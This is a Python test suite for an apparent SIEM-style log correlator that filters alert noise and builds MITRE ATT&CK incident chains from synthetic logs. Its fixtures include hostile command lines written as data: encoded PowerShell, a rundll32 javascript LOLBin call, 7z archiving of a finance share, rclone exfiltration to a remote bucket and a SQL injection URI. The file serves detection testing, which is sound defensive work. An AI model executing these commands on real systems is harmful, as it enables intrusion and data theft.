from pathlib import Path
import time

from app.correlator import analyze_events
from app.mitre import MitreCatalog
from app.parsers.detector import parse_logs


def test_correlator_suppresses_noise_and_builds_mitre_chain():
    lines = []
    # 80% alert-fatigue noise: perimeter drops, routine health checks, machine logoffs
    for i in range(45):
        lines.append(
            f"2026-12-12T08:{i:02d}:00Z fw-edge01 kernel: DENY IN=eth0 SRC=198.51.100.{i % 10 + 1} DST=10.10.1.5 PROTO=TCP DPT=23"
        )
    for i in range(45):
        lines.append(
            f"2026-12-12T08:{i:02d}:10Z waf-01 nginx: action=ALLOW src_ip=10.0.0.10 dst_ip=10.10.2.20 dst_port=443 uri=/healthz status=200"
        )

    # Real multi-stage attack: Brute force -> Valid Auth -> Encoded PowerShell -> Scheduled Task Persistence -> Lateral Movement
    lines.extend([
        "2026-12-12T09:00:01Z bastion-01 sshd[1001]: Failed password for svc_backup from 91.214.124.88 port 50001 ssh2",
        "2026-12-12T09:00:04Z bastion-01 sshd[1002]: Failed password for svc_backup from 91.214.124.88 port 50002 ssh2",
        "2026-12-12T09:00:08Z bastion-01 sshd[1003]: Failed password for svc_backup from 91.214.124.88 port 50003 ssh2",
        "2026-12-12T09:01:15Z bastion-01 sshd[1010]: Accepted password for svc_backup from 91.214.124.88 port 50010 ssh2",
        "2026-12-12T09:02:00Z bastion-01 sudo[1020]: svc_backup : TTY=pts/0 ; PWD=/home/svc_backup ; USER=root ; COMMAND=/bin/bash",
        '{"TimeCreated":"2026-12-12T09:04:00Z","Computer":"APP-01.kness.local","EventID":4624,"LogonType":3,"TargetUserName":"svc_backup","IpAddress":"91.214.124.88"}',
        '{"TimeCreated":"2026-12-12T09:05:00Z","Computer":"APP-01.kness.local","EventID":4688,"SubjectUserName":"svc_backup","NewProcessName":"powershell.exe","CommandLine":"powershell.exe -enc SQBFAFgA"}',
        '{"TimeCreated":"2026-12-12T09:06:00Z","Computer":"DC01.kness.local","EventID":4624,"LogonType":3,"TargetUserName":"svc_backup","IpAddress":"10.10.2.15"}',
        '{"TimeCreated":"2026-12-12T09:07:00Z","Computer":"DC01.kness.local","EventID":4698,"SubjectUserName":"svc_backup","TaskName":"\\\\Microsoft\\\\Windows\\\\SyncTask"}',
    ])

    events, warnings = parse_logs("\n".join(lines))
    assert warnings == []

    catalog = MitreCatalog.load_default()
    noise_stats, incidents = analyze_events(events, catalog)

    assert noise_stats.raw_events == 99
    assert noise_stats.noise_reduction_pct >= 70.0
    assert len(incidents) == 1

    inc = incidents[0]
    assert inc.priority == "CRITICAL"
    assert "svc_backup" in inc.affected_users
    assert "91.214.124.88" in inc.attacker_ips
    assert "DC01.kness.local" in inc.affected_hosts
    assert len(inc.attack_tree) >= 4
    for node in inc.attack_tree:
        assert catalog.get_technique(node.technique.technique_id) is not None
    assert "svc_backup" in inc.ticket_draft.markdown
    assert len(inc.ticket_draft.containment_steps) >= 3


def test_sample_kness_dataset_meets_kpi():
    sample = Path(__file__).resolve().parents[2] / "data" / "samples" / "kness_apt_scenario.log"
    events, _ = parse_logs(sample.read_text(encoding="utf-8"))
    catalog = MitreCatalog.load_default()
    noise_stats, incidents = analyze_events(events, catalog)
    assert noise_stats.noise_reduction_pct >= 70.0
    assert len(incidents) >= 1
    assert incidents[0].priority in {"CRITICAL", "HIGH"}


def test_demo_samples_meet_noise_and_volume_kpis():
    samples_dir = Path(__file__).resolve().parents[2] / "data" / "samples"

    noise_events, noise_warnings = parse_logs(
        (samples_dir / "kness_noise_storm.log").read_text(encoding="utf-8")
    )
    noise_stats, noise_incidents = analyze_events(
        noise_events,
        MitreCatalog.load_default(),
    )
    assert noise_warnings == []
    assert noise_stats.noise_reduction_pct > 95.0
    assert len(noise_incidents) == 1

    volume_events, volume_warnings = parse_logs(
        (samples_dir / "kness_high_volume_2000.log").read_text(encoding="utf-8")
    )
    volume_stats, _ = analyze_events(volume_events, MitreCatalog.load_default())
    assert volume_warnings == []
    assert volume_stats.raw_events >= 2000


def test_real_crisis_scenarios_scada_ad_and_dual_front():
    samples_dir = Path(__file__).resolve().parents[2] / "data" / "samples"
    catalog = MitreCatalog.load_default()

    # 1) SCADA / BESS ransomware crisis
    scada_events, scada_warns = parse_logs(
        (samples_dir / "kness_scada_ransomware_crisis.log").read_text(encoding="utf-8")
    )
    scada_stats, scada_incs = analyze_events(scada_events, catalog)
    assert scada_warns == []
    assert scada_stats.noise_reduction_pct >= 85.0
    assert len(scada_incs) == 1
    scada_techs = {n.technique.technique_id for n in scada_incs[0].attack_tree}
    assert {"T1003.001", "T1490", "T1489", "T1486", "T1070"} <= scada_techs
    for tid in scada_techs:
        assert catalog.get_technique(tid) is not None

    # 2) AD Kerberoasting & Solar PV blueprint exfiltration
    ad_events, ad_warns = parse_logs(
        (samples_dir / "kness_ad_kerberoast_exfil.log").read_text(encoding="utf-8")
    )
    ad_stats, ad_incs = analyze_events(ad_events, catalog)
    assert ad_warns == []
    assert ad_stats.noise_reduction_pct >= 85.0
    assert len(ad_incs) == 1
    ad_techs = {n.technique.technique_id for n in ad_incs[0].attack_tree}
    assert {"T1190", "T1558.003", "T1560", "T1071.004", "T1041"} <= ad_techs

    # 3) Dual-front simultaneous Linux Bastion + Finance ERP intrusion
    dual_events, dual_warns = parse_logs(
        (samples_dir / "kness_dual_front_incident.log").read_text(encoding="utf-8")
    )
    dual_stats, dual_incs = analyze_events(dual_events, catalog)
    assert dual_warns == []
    assert dual_stats.noise_reduction_pct >= 85.0
    assert len(dual_incs) == 2


def test_burst_deduplication_collapses_alert_flood():
    lines = [
        f"2026-12-12T09:00:{i % 50:02d}Z waf-01 nginx: action=BLOCK src_ip=45.95.147.12 dst_ip=10.10.2.20 dst_port=443 uri=/login?q=UNION+SELECT+1 status=403"
        for i in range(60)
    ]
    events, warnings = parse_logs("\n".join(lines))
    assert warnings == []

    catalog = MitreCatalog.load_default()
    noise_stats, incidents = analyze_events(events, catalog)

    assert noise_stats.raw_events == 60
    assert noise_stats.high_signal_events == 3
    assert noise_stats.suppressed_events == 57
    assert any(g.reason == "duplicate_alert_burst" and g.count == 57 for g in noise_stats.suppressed_groups)
    assert len(incidents) == 1
    assert incidents[0].attack_tree[0].technique.technique_id == "T1190"


def test_rdp_lolbin_kerberoasting_exfil_and_branching_graph():
    lines = [
        '{"TimeCreated":"2026-12-12T10:00:00Z","Computer":"WS-01.kness.local","EventID":4624,"LogonType":10,"TargetUserName":"m.melnyk","IpAddress":"185.220.101.77"}',
        '{"TimeCreated":"2026-12-12T10:01:00Z","Computer":"WS-01.kness.local","EventID":4688,"SubjectUserName":"m.melnyk","NewProcessName":"rundll32.exe","CommandLine":"rundll32.exe javascript:\\"..\\\\mshtml,RunHTMLApplication\\""}',
        '{"TimeCreated":"2026-12-12T10:02:00Z","Computer":"DC01.kness.local","EventID":4769,"TargetUserName":"m.melnyk","IpAddress":"10.10.5.12","TicketEncryptionType":"0x17","ServiceName":"sql_prod"}',
        '{"TimeCreated":"2026-12-12T10:03:00Z","Computer":"DC01.kness.local","EventID":4688,"SubjectUserName":"m.melnyk","NewProcessName":"7z.exe","CommandLine":"7z a C:\\\\Temp\\\\dump.7z C:\\\\Shares\\\\Finance"}',
        '{"TimeCreated":"2026-12-12T10:04:00Z","Computer":"DC01.kness.local","EventID":4688,"SubjectUserName":"m.melnyk","NewProcessName":"rclone.exe","CommandLine":"rclone copy C:\\\\Temp\\\\dump.7z remote:bucket"}',
    ]
    events, _ = parse_logs("\n".join(lines))
    catalog = MitreCatalog.load_default()

    _, incidents_uk = analyze_events(events, catalog, correlation_window_minutes=30, language="uk")
    assert len(incidents_uk) == 1
    inc = incidents_uk[0]
    tech_ids = {n.technique.technique_id for n in inc.attack_tree}
    assert {"T1021.001", "T1218.011", "T1558.003", "T1560", "T1041"} <= tech_ids
    assert inc.ticket_draft.language == "uk"
    assert "Скомпрометовані / уражені активи" in inc.ticket_draft.markdown
    assert any(n.parent_node_ids and n.pivot_reason for n in inc.attack_tree[1:])

    _, incidents_en = analyze_events(events, catalog, correlation_window_minutes=30, language="en")
    assert incidents_en[0].ticket_draft.language == "en"
    assert "Compromised / Affected Assets" in incidents_en[0].ticket_draft.markdown


def test_high_volume_3000_events_kpi_benchmark():
    lines: list[str] = []
    for i in range(1000):
        mm = (i // 60) % 60
        ss = i % 60
        lines.append(
            f"2026-12-12T08:{mm:02d}:{ss:02d}Z fw-edge01 kernel: DENY IN=eth0 SRC=198.51.100.{i % 200 + 1} DST=10.10.1.5 PROTO=TCP DPT=23"
        )
        lines.append(
            f"2026-12-12T08:{mm:02d}:{ss:02d}Z waf-01 nginx: action=ALLOW src_ip=10.0.1.{i % 20 + 1} dst_ip=10.10.2.20 dst_port=443 uri=/healthz status=200"
        )
        lines.append(
            f'{{"TimeCreated":"2026-12-12T08:{mm:02d}:{ss:02d}Z","Computer":"APP-01.kness.local","EventID":4634,"TargetUserName":"APP-01$","LogonType":3}}'
        )

    # Inject a 40-event alert flood + multi-stage intrusion (3045 total events)
    for i in range(40):
        lines.append(
            f"2026-12-12T09:00:{i % 30:02d}Z bastion-01 sshd[2000]: Failed password for svc_grid from 91.214.124.88 port {50000 + i} ssh2"
        )
    lines.extend([
        "2026-12-12T09:01:05Z bastion-01 sshd[2100]: Accepted password for svc_grid from 91.214.124.88 port 51000 ssh2",
        "2026-12-12T09:01:30Z bastion-01 sudo[2105]: svc_grid : TTY=pts/0 ; PWD=/home/svc_grid ; USER=root ; COMMAND=/bin/bash",
        '{"TimeCreated":"2026-12-12T09:02:10Z","Computer":"SCADA-GW01.kness.local","EventID":4624,"LogonType":10,"TargetUserName":"svc_grid","IpAddress":"91.214.124.88"}',
        '{"TimeCreated":"2026-12-12T09:02:45Z","Computer":"SCADA-GW01.kness.local","EventID":4688,"SubjectUserName":"svc_grid","NewProcessName":"powershell.exe","CommandLine":"powershell.exe -enc SQBFAFgA"}',
        '{"TimeCreated":"2026-12-12T09:03:20Z","Computer":"SCADA-GW01.kness.local","EventID":1102,"SubjectUserName":"svc_grid","Message":"Audit log cleared"}',
    ])

    raw_batch = "\n".join(lines)
    catalog = MitreCatalog.load_default()

    started = time.perf_counter()
    events, warnings = parse_logs(raw_batch)
    noise_stats, incidents = analyze_events(events, catalog)
    elapsed_sec = time.perf_counter() - started

    assert warnings == []
    assert noise_stats.raw_events == 3045
    assert elapsed_sec < 2.0  # KPI target is < 60s; local engine runs in < 2s
    assert noise_stats.noise_reduction_pct >= 95.0
    assert len(incidents) == 1
    assert incidents[0].priority == "CRITICAL"
    for node in incidents[0].attack_tree:
        assert catalog.get_technique(node.technique.technique_id) is not None
